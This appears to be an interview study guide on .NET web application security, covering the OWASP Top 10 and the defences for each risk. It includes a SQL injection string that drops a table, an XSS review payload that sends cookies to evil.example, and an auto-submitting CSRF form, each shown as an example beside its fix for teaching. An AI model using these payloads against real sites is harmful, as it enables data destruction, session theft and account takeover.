## Thinking like an attacker
**In plain words:** **Web security** means assuming every request might come from someone trying to steal data, take over accounts, or break the system, and designing so they can't. The **OWASP Top 10** is the industry's list of the most common and dangerous web application weaknesses; interviewers expect you to know the main ones and how .NET defends against them.

> **Real life:** A restaurant doesn't just lock the front door. It checks who enters the kitchen, doesn't leave the cash drawer open, checks that delivery people are really from the supplier, and keeps the safe's code out of the staff room notice board.

Golden rules:

| Rule | Meaning |
|---|---|
| Never trust input | Everything from the client (body, query, headers, cookies, files) can be forged |
| Least privilege | Every user, service and database login gets only the access it needs |
| Defence in depth | Several layers, so one mistake isn't fatal |
| Secure by default | Deny unless explicitly allowed; safe settings out of the box |
| Don't roll your own crypto or auth | Use proven libraries and identity providers |

## SQL injection
**In plain words:** **SQL injection** happens when user input is **glued into a SQL string**, so the input can change the **meaning** of the query. An attacker types SQL instead of a name, and can read or delete data.

```csharp
// ❌ Vulnerable: input becomes part of the SQL text
var city = request.Query["city"];                         // attacker sends:  ' OR 1=1; DROP TABLE Orders;--
var sql = "SELECT * FROM Restaurants WHERE City = '" + city + "'";
var rows = await db.Restaurants.FromSqlRaw(sql).ToListAsync();
//   → SELECT * FROM Restaurants WHERE City = '' OR 1=1; DROP TABLE Orders;--'
```

```csharp
// ✅ Safe: parameters. The input is treated as DATA, never as SQL.
var safe1 = await db.Restaurants.Where(r => r.City == city).ToListAsync();                 // LINQ → @p0 parameter
var safe2 = await db.Restaurants.FromSql($"SELECT * FROM Restaurants WHERE City = {city}").ToListAsync();   // interpolation → parameter
var safe3 = await conn.QueryAsync<Restaurant>("SELECT * FROM Restaurants WHERE City = @City", new { City = city }); // Dapper
```

**How EF Core protects you:** LINQ queries always send values as **parameters** (`@p0`). `FromSql` and `SqlQuery` turn **interpolated** values into parameters too. Only `FromSqlRaw`/`ExecuteSqlRaw` with **string concatenation** is dangerous.

> **Watch out:** Parameters can't be used for **column or table names**, for example a user-chosen sort column. Map allowed values with a whitelist (`"price" → o => o.Price`) and never pass raw input into `ORDER BY`.

> Remember: never concatenate input into SQL; LINQ, FromSql($"") and Dapper @params are parameterised and safe.

## XSS: cross-site scripting
**In plain words:** **XSS** happens when an attacker gets **their JavaScript to run in other users' browsers** on your site, for example by saving a "restaurant review" containing `<script>`. That script can steal session data or act as the victim.

```text
 Review text saved by attacker:   Great food! <script>fetch('https://evil.example/?c='+document.cookie)</script>
 Shown to every visitor → the script runs in THEIR browser, on YOUR site
```

Defences:

| Defence | How |
|---|---|
| **Encode output** | Razor (`@review.Text`), React and Angular encode by default; avoid `Html.Raw`, `innerHTML`, `dangerouslySetInnerHTML` with user data |
| Sanitize rich text | If you must allow some HTML, use a sanitiser library (HtmlSanitizer) with a strict allow-list |
| **Content-Security-Policy** header | Tells the browser which scripts may run (blocks inline/injected scripts) |
| **HttpOnly** cookies | JavaScript can't read the session cookie even if XSS happens |
| Validate input | Reject what clearly doesn't belong (a phone number with `<`) |

```csharp
app.Use(async (ctx, next) =>
{
    ctx.Response.Headers.ContentSecurityPolicy = "default-src 'self'; script-src 'self'; object-src 'none'; frame-ancestors 'none'";
    ctx.Response.Headers.XContentTypeOptions = "nosniff";
    await next();
});
```

> Remember: XSS = attacker's script running in your users' browsers; encode output, sanitize rich text, set a CSP, use HttpOnly cookies.

## CSRF: cross-site request forgery
**In plain words:** **CSRF** tricks a **logged-in user's browser** into sending a request they didn't intend. The user visits an evil page, and it silently submits a form to `quickbite.app/account/change-email`. The browser **automatically attaches the user's cookies**, so the request looks genuine.

```text
 1. Priya is logged in to quickbite.app (auth cookie stored in her browser)
 2. She opens evil.example, which contains:
      <form action="https://quickbite.app/account/email" method="post"><input name="email" value="attacker@evil.example"></form>
      <script>document.forms[0].submit()</script>
 3. Browser sends the POST WITH Priya's cookie → her email is changed
```

| Defence | How |
|---|---|
| **Antiforgery tokens** | A secret token in the form that evil sites can't read; ASP.NET Core MVC/Razor Pages validate it automatically (`[ValidateAntiForgeryToken]`, `app.UseAntiforgery()`) |
| **SameSite cookies** | `SameSite=Lax` or `Strict`: the browser doesn't send the cookie on cross-site POSTs |
| Bearer tokens instead of cookies | APIs using `Authorization: Bearer` headers aren't vulnerable, because browsers don't attach them automatically |
| Don't change state on GET | GET requests must never modify data |

> Remember: CSRF abuses automatically-sent cookies; defend with antiforgery tokens + SameSite cookies; token-in-header APIs are immune.

## Broken access control
**In plain words:** The **#1 risk** in the OWASP Top 10: users can do or see things they shouldn't. The classic case is **IDOR** (Insecure Direct Object Reference): changing `/orders/1042` to `/orders/1043` shows **someone else's** order, because the code only checked "logged in", not "is it yours".

```csharp
// ❌ Any logged-in user can read any order
app.MapGet("/api/orders/{id:int}", async (int id, QuickBiteDb db) =>
    await db.Orders.FindAsync(id)).RequireAuthorization();

// ✅ Scope every query to the current user
app.MapGet("/api/orders/{id:int}", async (int id, ClaimsPrincipal user, QuickBiteDb db) =>
{
    var customerId = int.Parse(user.FindFirstValue(ClaimTypes.NameIdentifier)!);
    var order = await db.Orders.AsNoTracking().SingleOrDefaultAsync(o => o.Id == id && o.CustomerId == customerId);
    return order is null ? Results.NotFound() : Results.Ok(order);     // 404 hides whether it exists
}).RequireAuthorization();
```

Other forms: users reaching admin endpoints, **mass assignment** (sending `"isAdmin": true` in a profile update; fix it with input DTOs), and changing a `price` field the client shouldn't control.

> Remember: check ownership on every object, deny by default, accept only DTO fields users may set.

## Secrets management
**In plain words:** Secrets (database passwords, API keys, signing keys) must **never be in source code or Git**. Once committed, assume they're leaked, because Git history keeps them forever.

| Environment | Where secrets live |
|---|---|
| Your laptop | `dotnet user-secrets` |
| CI/CD | Pipeline secret variables (GitHub Actions secrets, Azure DevOps variable groups) |
| Production | **Azure Key Vault** / AWS Secrets Manager, accessed with a **managed identity** (no password needed at all) |

```csharp
builder.Configuration.AddAzureKeyVault(new Uri("https://quickbite-kv.vault.azure.net/"), new DefaultAzureCredential());
// Code just reads builder.Configuration["Payments:Razorpay:KeySecret"] as usual
```

> **Watch out:** If a secret is ever committed, **rotate it immediately** (create a new one and revoke the old). Deleting the commit isn't enough. Enable secret scanning (GitHub push protection) to catch mistakes before they land.

> Remember: no secrets in code; user-secrets locally, a vault + managed identity in production; leaked = rotate.

## HTTPS, HSTS and security headers
**In plain words:** **HTTPS** encrypts traffic so nobody on the network (public Wi-Fi, ISPs) can read or change it: passwords, tokens and personal data included. **HSTS** tells browsers "**only ever use HTTPS** for this site", so an attacker can't downgrade a user to plain HTTP.

```csharp
if (!app.Environment.IsDevelopment())
{
    app.UseHsts();                     // Strict-Transport-Security: max-age=... (browsers remember HTTPS-only)
}
app.UseHttpsRedirection();             // http:// → https://

builder.Services.AddHsts(o => { o.MaxAge = TimeSpan.FromDays(365); o.IncludeSubDomains = true; o.Preload = true; });
```

| Header | Protects against |
|---|---|
| `Strict-Transport-Security` | Downgrade to HTTP, cookie theft on networks |
| `Content-Security-Policy` | XSS, unwanted scripts |
| `X-Content-Type-Options: nosniff` | Browsers guessing file types (script disguised as an image) |
| `X-Frame-Options: DENY` / CSP `frame-ancestors` | Clickjacking (your page hidden inside an evil one) |
| `Referrer-Policy: strict-origin-when-cross-origin` | Leaking URLs with ids/tokens to other sites |

> Remember: HTTPS everywhere, HSTS in production, plus a few security headers.

## The OWASP Top 10 in one table
| # | Risk (2021 list) | .NET defence |
|---|---|---|
| A01 | Broken access control | `[Authorize]`, policies, ownership checks on every object, deny by default |
| A02 | Cryptographic failures | HTTPS/HSTS, Data Protection API, Identity's password hashing, never MD5/SHA1 for passwords |
| A03 | Injection (SQL, command) | EF Core/Dapper parameters, no string-built SQL or shell commands |
| A04 | Insecure design | Threat modelling, rate limits on login/OTP, business-rule checks on the server |
| A05 | Security misconfiguration | No developer exception page in production, minimal CORS, security headers, remove defaults |
| A06 | Vulnerable/outdated components | `dotnet list package --vulnerable`, Dependabot, keep .NET patched |
| A07 | Identification and authentication failures | Identity or an IdP, MFA, lockout, short-lived tokens, secure cookies |
| A08 | Software and data integrity failures | Signed packages, protected CI/CD, don't deserialise untrusted types (no `BinaryFormatter`) |
| A09 | Security logging and monitoring failures | Structured logs of logins, failures and admin actions; alerts |
| A10 | Server-side request forgery (SSRF) | Validate/allow-list URLs the server fetches; block internal addresses |

> Remember: access control, injection and misconfiguration cause most real breaches; .NET gives you safe defaults, so don't switch them off.

## Interview answers
**How does EF Core protect against SQL injection?**
EF Core never puts values directly into SQL text. LINQ queries are translated into SQL with every value sent as a typed parameter (`@p0`), so input can only ever be data, never SQL syntax. For raw SQL, `FromSql` and `SqlQuery` take an interpolated string and convert each interpolated value into a parameter as well. The risk returns only if you build SQL by concatenation and pass it to `FromSqlRaw`/`ExecuteSqlRaw`, or put user input into identifiers like column names for sorting, which should be whitelisted instead.

**What's the difference between XSS and CSRF?**
XSS injects attacker-controlled script that runs in victims' browsers on your site, and is defended by output encoding, sanitisation, a Content-Security-Policy and HttpOnly cookies. CSRF makes a victim's browser send an unwanted authenticated request using cookies the browser attaches automatically, and is defended by antiforgery tokens, SameSite cookies, and not using cookie auth for APIs. XSS abuses the user's trust in the site; CSRF abuses the site's trust in the user's browser.

**What is the most common web vulnerability, and how do you prevent it?**
Broken access control, such as IDOR, where changing an id exposes another user's data. Every endpoint enforces authorization and every query is scoped to what the current user owns or may access, with resource-based authorization and policies. It's denied by default, and input DTOs prevent mass assignment.
